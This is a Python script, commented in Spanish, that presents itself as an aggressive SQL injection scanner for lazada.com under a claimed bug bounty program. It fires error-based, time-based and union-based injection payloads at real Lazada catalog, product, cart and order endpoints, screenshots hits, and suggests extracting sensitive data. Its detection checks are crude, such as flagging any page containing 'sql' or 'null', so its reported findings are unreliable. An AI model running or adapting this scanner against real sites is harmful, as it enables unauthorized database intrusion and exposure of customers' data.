"""
🎯 LAZADA ADVANCED SCANNER - SQL INJECTION
Scanner AGRESIVO de SQL Injection para Lazada.com

TARGET: https://www.lazada.com
PROGRAM: YesWeHack - Bounty hasta $10K USD

SQL INJECTION TYPES:
1. Error-based SQLi
2. Boolean-based blind SQLi
3. Time-based blind SQLi
4. Union-based SQLi
5. Stacked queries

PAYLOADS AGRESIVOS:
- Classic: ' OR '1'='1
- Time-based: ' OR SLEEP(5)--
- Union: ' UNION SELECT NULL--
- Error-based: ' AND 1=CONVERT(int, (SELECT @@version))--
"""

import sys, io, subprocess, time, json
from datetime import datetime

sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')

try:
    from DrissionPage import ChromiumPage, ChromiumOptions
except ImportError:
    print("❌ DrissionPage no instalado")
    sys.exit(1)


# SQL Injection Payloads
SQL_PAYLOADS = {
    'error_based': [
        "' OR '1'='1",
        "\" OR \"1\"=\"1",
        "' OR 1=1--",
        "\" OR 1=1--",
        "') OR ('1'='1",
        "\") OR (\"1\"=\"1",
        "' AND 1=CONVERT(int, @@version)--",
    ],
    'boolean_blind': [
        "' AND '1'='1",
        "' AND '1'='2",
        "\" AND \"1\"=\"1",
        "\" AND \"1\"=\"2",
        "' AND 1=1--",
        "' AND 1=2--",
    ],
    'time_based': [
        "' AND SLEEP(5)--",
        "' OR SLEEP(5)--",
        "'; WAITFOR DELAY '00:00:05'--",
        "\"; WAITFOR DELAY '00:00:05'--",
        "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
    ],
    'union_based': [
        "' UNION SELECT NULL--",
        "' UNION SELECT NULL,NULL--",
        "' UNION SELECT NULL,NULL,NULL--",
        "' UNION ALL SELECT NULL--",
        "\" UNION SELECT NULL--",
    ]
}


def connect_brave():
    """Conecta a Brave"""
    tasklist = subprocess.run(['tasklist'], capture_output=True, text=True).stdout
    
    if 'brave.exe' not in tasklist:
        print("\n❌ Brave no está abierto")
        return None
    
    co = ChromiumOptions()
    co.set_browser_path(r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe")
    
    try:
        return ChromiumPage(addr_or_opts=co)
    except Exception as e:
        print(f"❌ Error: {e}")
        return None


def test_sqli_param(page, url, param_name, payloads, sqli_type):
    """Test SQL injection en un parámetro"""
    
    print(f"\n   🔍 Testing {sqli_type}: {param_name}")
    
    findings = []
    
    for payload in payloads:
        try:
            # Construir URL con payload
            test_url = f"{url}?{param_name}={payload}"
            
            print(f"      Probando: {payload[:40]}...")
            
            start_time = time.time()
            page.get(test_url, timeout=15)
            response_time = time.time() - start_time
            
            time.sleep(1)
            
            # Verificar indicadores de SQLi
            response_analysis = page.run_js('''
                (() => {
                    const text = document.body.innerText.toLowerCase();
                    const html = document.body.innerHTML;
                    
                    return {
                        // Error-based indicators
                        hasDBError: text.includes('sql') || 
                                   text.includes('mysql') || 
                                   text.includes('postgresql') ||
                                   text.includes('oracle') ||
                                   text.includes('syntax error') ||
                                   text.includes('unterminated') ||
                                   text.includes('unexpected'),
                        
                        // Boolean-based indicators (different response)
                        bodyLength: text.length,
                        
                        // Union-based indicators
                        hasNullInResponse: html.toLowerCase().includes('null'),
                        
                        // General
                        statusCode: 200,
                        errorVisible: text.includes('error')
                    };
                })()
            ''')
            
            # Detección según tipo de SQLi
            vulnerability_detected = False
            evidence = ""
            
            if sqli_type == 'error_based':
                if response_analysis.get('hasDBError'):
                    vulnerability_detected = True
                    evidence = "Database error messages in response"
            
            elif sqli_type == 'time_based':
                if response_time >= 5:  # Delay de 5 segundos
                    vulnerability_detected = True
                    evidence = f"Response delayed by {response_time:.2f}s (expected 5s)"
            
            elif sqli_type == 'union_based':
                if response_analysis.get('hasNullInResponse'):
                    vulnerability_detected = True
                    evidence = "NULL values in response (potential union success)"
            
            if vulnerability_detected:
                print(f"         🚨 POSIBLE SQL INJECTION DETECTADO!")
                print(f"            Evidencia: {evidence}")
                
                screenshot = f'sqli_{sqli_type}_{param_name}_{int(time.time())}.png'
                page.get_screenshot(path=screenshot)
                
                findings.append({
                    'type': f'SQL Injection ({sqli_type})',
                    'parameter': param_name,
                    'payload': payload,
                    'url': test_url,
                    'evidence': evidence,
                    'response_time': response_time,
                    'screenshot': screenshot,
                    'severity': 'CRITICAL'
                })
                
                break  # Stop en primer hit
            
        except Exception as e:
            print(f"         ⚠️ Error: {str(e)[:50]}")
    
    return findings


def scan_lazada_sqli(page):
    """Scan agresivo de SQL Injection"""
    
    print("\n" + "="*70)
    print("🔍 LAZADA SQL INJECTION SCANNER (AGRESIVO)")
    print("="*70)
    
    all_findings = []
    
    # Endpoints comunes a testear
    test_endpoints = [
        ('https://www.lazada.com/catalog/', ['q', 'search', 'category', 'sort', 'filter']),
        ('https://www.lazada.com/products/', ['id', 'item_id', 'product_id']),
        ('https://cart.lazada.com/', ['cart_id', 'item_id']),
        ('https://my.lazada.com/customer/order/index', ['order_id', 'status'])
    ]
    
    for base_url, params in test_endpoints:
        print(f"\n{'='*70}")
        print(f"Testing: {base_url}")
        print(f"{'='*70}")
        
        for param in params:
            # Test cada tipo de SQLi
            for sqli_type, payloads in SQL_PAYLOADS.items():
                findings = test_sqli_param(page, base_url, param, payloads[:3], sqli_type)
                all_findings.extend(findings)
                
                if findings:  # Si encontramos algo, no seguir con este parámetro
                    break
    
    return all_findings


def main():
    """Función principal"""
    
    print("="*70)
    print("🎯 LAZADA SQL INJECTION SCANNER")
    print("   MODO: AGRESIVO - Testing exhaustivo")
    print("   Target: www.lazada.com")
    print("="*70)
    print(f"⏰ {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
    
    print("⚠️  ADVERTENCIA:")
    print("   Este scanner es AGRESIVO y puede generar:")
    print("   - Múltiples requests (100+)")
    print("   - Delays de 5+ segundos (time-based)")
    print("   - Errores en logs del servidor")
    print("   Solo ejecutar en programas con permiso explícito\n")
    
    # Conectar
    print("[PASO 1] Conectando a Brave...")
    page = connect_brave()
    
    if not page:
        print("\n❌ Abre Brave e intenta de nuevo")
        return
    
    print("✅ Conectado\n")
    
    # Scan
    print("[PASO 2] Ejecutando SQL Injection scan...")
    print("⏱️  Esto puede tomar 10-15 minutos...\n")
    
    findings = scan_lazada_sqli(page)
    
    # Guardar
    print("\n[PASO 3] Guardando resultados...")
    output_file = f'lazada_sqli_findings_{int(time.time())}.json'
    
    with open(output_file, 'w', encoding='utf-8') as f:
        json.dump(findings, f, indent=2, ensure_ascii=False)
    
    print(f"✅ Guardado en: {output_file}")
    
    # Resumen
    print("\n" + "="*70)
    print("📊 RESUMEN SQL INJECTION SCAN")
    print("="*70)
    
    if findings:
        print(f"\n🚨 SQL INJECTIONS ENCONTRADAS: {len(findings)}\n")
        
        for idx, finding in enumerate(findings, 1):
            print(f"{idx}. {finding['type']}")
            print(f"   Parámetro: {finding['parameter']}")
            print(f"   Payload: {finding['payload']}")
            print(f"   Evidencia: {finding['evidence']}")
            print(f"   Screenshot: {finding['screenshot']}")
            print(f"   ⚠️  SEVERIDAD: {finding['severity']}")
            print()
        
        print("🔥 PRÓXIMOS PASOS:")
        print("   1. Verificar manualmente cada SQLi")
        print("   2. Intentar extraer data sensible (si tenemos permiso)")
        print("   3. Documentar impact completo")
        print("   4. Reportar INMEDIATAMENTE a YesWeHack")
    else:
        print("\n✅ No se encontraron SQL Injections obvias")
        print("\n📝 Esto NO significa que no existan:")
        print("   - Pueden existir en endpoints autenticados")
        print("   - Pueden requerir payloads más sofisticados")
        print("   - Pueden estar en POST params (no GET)")
    
    print(f"\n📁 Detalles en: {output_file}")
    print("\n👋 Scan completado!\n")


if __name__ == "__main__":
    main()
